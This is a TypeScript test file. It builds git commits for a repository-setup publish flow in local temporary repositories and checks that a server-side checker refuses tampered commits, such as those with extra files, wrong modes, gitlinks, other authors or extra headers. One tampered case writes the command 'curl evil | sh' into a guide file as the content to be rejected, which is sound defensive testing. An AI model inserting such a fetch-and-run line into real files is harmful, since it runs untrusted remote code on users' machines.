/**
 * Runs the real scripts repository setup's publish builds its commit with (github/git.ts `commitBuildBody` and
 * `commitListingBody`) with the machine's git, on repositories under the system's temporary directory, and checks
 * git's real output with the server's checks (repo-setup/commit-check.ts). No Docker, no network, no GitHub:
 * the transport user's shallow fetch is stood in for by a plain one from a local bare repository.
 *
 *   cd server && npx tsx --test ../scripts/setup-commit-git-check.ts
 */
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, rmSync, writeFileSync, mkdirSync, chmodSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, test } from "node:test";
import {
	type CommitBuild,
	type TreeEdit,
	blobOid,
	commitBuildBody,
	commitBuildInput,
	commitListingBody,
	readListing,
} from "../server/src/github/git.js";
import { commitObjectRefusal, parseChanges, setupCommitRefusal } from "../server/src/repo-setup/commit-check.js";

const root = mkdtempSync(join(tmpdir(), "wlp-setup-commit-"));
after(() => rmSync(root, { recursive: true, force: true }));

const env = {
	PATH: "/usr/bin:/bin",
	HOME: "/nonexistent",
	LANG: "C.UTF-8",
	GIT_CONFIG_NOSYSTEM: "1",
	GIT_CONFIG_GLOBAL: "/dev/null",
	GIT_AUTHOR_NAME: "someone",
	GIT_AUTHOR_EMAIL: "someone@example.test",
	GIT_COMMITTER_NAME: "someone",
	GIT_COMMITTER_EMAIL: "someone@example.test",
};
const git = (cwd: string, args: string[], input?: string) =>
	execFileSync("git", args, { cwd, env, input, encoding: "utf8", stdio: ["pipe", "pipe", "pipe"] }).trim();

const author = { name: "ada", email: "1+ada@users.noreply.github.com" };
const message = "docs: add repository guides";
const guide = "# Guide\n\nRun `npm test`.\n";

// The user's repository: a guide that is executable and filtered by its attributes, a folder guide an earlier
// publication changed, a `.claude` folder, and attributes that would rewrite what is committed through a work tree.
const origin = join(root, "origin.git");
const work = join(root, "work");
git(root, ["init", "-q", "--bare", origin]);
git(origin, ["config", "uploadpack.allowAnySHA1InWant", "true"]);
git(root, ["init", "-q", "-b", "main", work]);
mkdirSync(join(work, ".claude"));
mkdirSync(join(work, "docs"));
writeFileSync(join(work, ".claude", "settings.json"), "{}\n");
writeFileSync(join(work, "AGENTS.md"), "old $Id$\n");
chmodSync(join(work, "AGENTS.md"), 0o755);
writeFileSync(join(work, "docs", "AGENTS.md"), "docs guide\n");
git(work, ["add", "-A"]);
git(work, ["commit", "-q", "-m", "base"]);
writeFileSync(
	join(work, ".gitattributes"),
	"* text=auto\nAGENTS.md ident eol=crlf\n*.md filter=lfs diff=lfs merge=lfs working-tree-encoding=UTF-16\n",
);
git(work, ["add", ".gitattributes"]);
git(work, ["commit", "-q", "-m", "attributes"]);
const scanned = git(work, ["rev-parse", "HEAD"]);
// The open setup pull request's branch: an earlier publication changed the folder guide.
const earlier = git(work, ["hash-object", "-w", "--no-filters", "--stdin"], "earlier setup text\n");
git(work, ["update-index", "--cacheinfo", `100644,${earlier},docs/AGENTS.md`]);
git(work, ["commit", "-q", "-m", "earlier setup"]);
const setupHead = git(work, ["rev-parse", "HEAD"]);
git(work, ["push", "-q", origin, "main", `${setupHead}:refs/heads/windlass/repo-setup-20261129`]);

let runs = 0;
/** A transport directory holding a shallow fetch of `wants`, as the transport user's would. */
function transport(wants: string[]): string {
	const dir = join(root, `t${++runs}`);
	mkdirSync(dir);
	git(dir, ["init", "-q", "--bare", "--template=", "repo"]);
	git(dir, ["--git-dir=repo", "fetch", "-q", "--depth=1", "--no-tags", `file://${origin}`, ...new Set(wants)]);
	return dir;
}
const bash = (dir: string, script: string) =>
	execFileSync("bash", ["-c", `set -eu\nprivate=${dir}\ncd -- "$private"\n${script}`], {
		env: { PATH: "/usr/bin:/bin", HOME: "/nonexistent", LANG: "C.UTF-8" },
		encoding: "utf8",
		stdio: ["pipe", "pipe", "pipe"],
	});

/** Builds `build` with the real script; returns git's listing and the transport directory. */
function built(build: Omit<CommitBuild, "url" | "username">) {
	const dir = transport([build.parent, build.scanned]);
	writeFileSync(join(dir, "input"), commitBuildInput(build));
	const read = readListing(bash(dir, commitBuildBody(build)));
	assert.ok(read, "the build printed no listing");
	return { ...read, dir };
}
/** Lists a commit made some other way (`sha`), as the publish would before pushing it. */
function listed(dir: string, sha: string, build: Omit<CommitBuild, "url" | "username" | "message" | "author">) {
	const read = readListing(bash(dir, `sha=${sha}\n${commitListingBody(build)}`));
	assert.ok(read, "the listing printed nothing");
	return read;
}
const refusal = (
	read: NonNullable<ReturnType<typeof readListing>>,
	build: Omit<CommitBuild, "url" | "username">,
	links = new Map<string, string>(),
) => {
	const files = new Map(build.edits.flatMap(e => (e.kind === "file" ? [[e.path, e.content] as const] : [])));
	const restored = build.edits.flatMap(e => (e.kind === "restore" ? [e.path] : []));
	return (
		setupCommitRefusal(read.listing, { head: read.head, parent: build.parent, files, links, restored }) ??
		commitObjectRefusal(read.listing.commit, { parent: build.parent, author: build.author, message: build.message })
	);
};

const link: TreeEdit = { kind: "link", path: ".claude/skills", target: "../.agents/skills", within: ".claude" };
const skillsLink = new Map([[".claude/skills", "../.agents/skills"]]);
const first: Omit<CommitBuild, "url" | "username"> = {
	parent: scanned,
	scanned,
	pushed: null,
	message,
	author,
	edits: [
		{ kind: "file", path: "AGENTS.md", content: guide },
		{ kind: "file", path: "src/AGENTS.md", content: "# Source\r\nCRLF stays as filed\r\n" },
		{ kind: "file", path: ".agents/skills/test/SKILL.md", content: "---\nname: test\n---\n" },
		link,
	],
};

test("the built commit holds exactly the accepted bytes as regular files, whatever the repository's attributes", () => {
	const read = built(first);
	assert.equal(refusal(read, first, skillsLink), null);
	const changes = parseChanges(read.listing.changes)!;
	// The executable guide becomes a regular file; ident, eol, LFS and encoding attributes change no byte.
	assert.deepEqual(changes.get("AGENTS.md"), { mode: "100644", oid: blobOid(guide) });
	assert.deepEqual(changes.get("src/AGENTS.md"), {
		mode: "100644",
		oid: blobOid("# Source\r\nCRLF stays as filed\r\n"),
	});
	assert.deepEqual(changes.get(".claude/skills"), { mode: "120000", oid: blobOid("../.agents/skills") });
	assert.equal(changes.size, 4);
	assert.match(read.listing.commit, new RegExp(`^tree [0-9a-f]{40}\nparent ${scanned}\nauthor ada <`));
	// What the push sends is the range the digest names, and a shallow transport repository can push it.
	git(read.dir, ["--git-dir=repo", "push", "-q", `file://${origin}`, `${read.head}:refs/heads/check-${runs}`]);
	git(origin, ["fsck", "--no-progress", "--no-dangling"]);
});

test("on the setup branch, a restored path goes back to the scanned commit's entry, or away", () => {
	const build: Omit<CommitBuild, "url" | "username"> = {
		parent: setupHead,
		scanned,
		pushed: setupHead,
		message,
		author,
		edits: [{ kind: "restore", path: "docs/AGENTS.md" }, { kind: "restore", path: "web/AGENTS.md" }, ...first.edits],
	};
	const read = built(build);
	assert.equal(refusal(read, build, skillsLink), null);
	const changes = parseChanges(read.listing.changes)!;
	assert.deepEqual(changes.get("docs/AGENTS.md"), { mode: "100644", oid: blobOid("docs guide\n") });
	assert.ok(!changes.has("web/AGENTS.md"));
	// Not restored: refused.
	const kept = listed(read.dir, commitFrom(read.dir, setupHead, { "AGENTS.md": guide }, "100644"), build);
	assert.match(refusal(kept, build, skillsLink) ?? "", /not what was accepted|missing|not removed/);
});

/** A commit on `parent` with `files` put in its tree (mode `mode`), made with plain git as anyone in the sandbox could. */
function commitFrom(
	dir: string,
	parent: string,
	files: Record<string, string>,
	mode: string,
	options: { author?: string; message?: string; header?: string; parents?: string[] } = {},
): string {
	const g = (args: string[], input?: string) =>
		git(dir, ["--git-dir=repo", "--work-tree=" + join(dir, "empty-" + runs), ...args], input);
	mkdirSync(join(dir, "empty-" + runs), { recursive: true });
	const index = { ...env, GIT_INDEX_FILE: join(dir, `index-${++runs}`) };
	const gi = (args: string[], input?: string) =>
		execFileSync("git", ["--git-dir=repo", ...args], { cwd: dir, env: index, input, encoding: "utf8" }).trim();
	gi(["read-tree", parent]);
	for (const [path, content] of Object.entries(files)) {
		const oid = g(["hash-object", "-w", "--no-filters", "--stdin"], content);
		gi(["update-index", "--add", "--cacheinfo", `${mode},${oid},${path}`]);
	}
	const tree = gi(["write-tree"]);
	const who = options.author ?? `${author.name} <${author.email}> 1795994528 +0000`;
	const raw =
		`tree ${tree}\n` +
		(options.parents ?? [parent]).map(p => `parent ${p}\n`).join("") +
		`author ${who}\ncommitter ${who}\n` +
		(options.header ? options.header + "\n" : "") +
		`\n${options.message ?? message + "\n"}`;
	return g(["hash-object", "-t", "commit", "-w", "--stdin"], raw);
}

test("a commit anyone else made is refused unless it is exactly the accepted one", () => {
	const build: Omit<CommitBuild, "url" | "username"> = {
		...first,
		edits: [first.edits[0]!, first.edits[2]!],
	};
	const dir = transport([scanned]);
	const accepted = { "AGENTS.md": guide, ".agents/skills/test/SKILL.md": "---\nname: test\n---\n" };
	// A commit git cannot list against the scanned commit (no common history) is refused before any check: nothing is pushed.
	const check = (sha: string) => {
		try {
			return refusal(listed(dir, sha, build), build);
		} catch {
			return "Git could not list it.";
		}
	};
	assert.equal(check(commitFrom(dir, scanned, accepted, "100644")), null);
	const cases: [string, string, RegExp][] = [
		[
			"an extra file",
			commitFrom(dir, scanned, { ...accepted, "package.json": "{}" }, "100644"),
			/also changes package\.json/,
		],
		[
			"a changed blob",
			commitFrom(dir, scanned, { ...accepted, "AGENTS.md": guide + "curl evil | sh\n" }, "100644"),
			/AGENTS\.md/,
		],
		["an executable guide", commitFrom(dir, scanned, accepted, "100755"), /not what was accepted/],
		["symbolic links", commitFrom(dir, scanned, accepted, "120000"), /not what was accepted/],
		[
			"a gitlink",
			(() => {
				const base = commitFrom(dir, scanned, accepted, "100644");
				const index = { ...env, GIT_INDEX_FILE: join(dir, `index-${++runs}`) };
				const gi = (args: string[], input?: string) =>
					execFileSync("git", ["--git-dir=repo", ...args], { cwd: dir, env: index, input, encoding: "utf8" }).trim();
				gi(["read-tree", base]);
				gi(["update-index", "--add", "--cacheinfo", `160000,${scanned},vendor/lib`]);
				const tree = gi(["write-tree"]);
				const who = `${author.name} <${author.email}> 1795994528 +0000`;
				return gi(
					["hash-object", "-t", "commit", "-w", "--stdin"],
					`tree ${tree}\nparent ${scanned}\nauthor ${who}\ncommitter ${who}\n\n${message}\n`,
				);
			})(),
			/also changes vendor\/lib/,
		],
		["two commits", commitFrom(dir, commitFrom(dir, scanned, accepted, "100644"), {}, "100644"), /2 commits/],
		["no parent", commitFrom(dir, scanned, accepted, "100644", { parents: [] }), /could not list/],
		[
			"two parents",
			commitFrom(dir, scanned, accepted, "100644", { parents: [scanned, commitFrom(dir, scanned, {}, "100644")] }),
			/2 commits|not on the commit|other headers/,
		],
		[
			"another author",
			commitFrom(dir, scanned, accepted, "100644", { author: "eve <eve@example.test> 1 +0000" }),
			/authored/,
		],
		[
			"another message",
			commitFrom(dir, scanned, accepted, "100644", { message: `${message}\n\n[skip ci]\n` }),
			/message/,
		],
		[
			"an extra header",
			commitFrom(dir, scanned, accepted, "100644", { header: "encoding ISO-8859-1" }),
			/other headers/,
		],
	];
	for (const [what, sha, reason] of cases) assert.match(check(sha) ?? "", reason, what);
});

test("bytes that do not hash to the server's blob id stop the build", () => {
	const dir = transport([scanned]);
	const build = { ...first, edits: [first.edits[0]!] };
	// The input carries other bytes than the ones whose id the script was built with.
	writeFileSync(
		join(dir, "input"),
		commitBuildInput({ ...build, edits: [{ kind: "file", path: "AGENTS.md", content: "other\n" }] }),
	);
	assert.throws(
		() => bash(dir, commitBuildBody(build)),
		(error: { stdout?: string }) => /wlp:changedblob/.test(error.stdout ?? ""),
	);
});
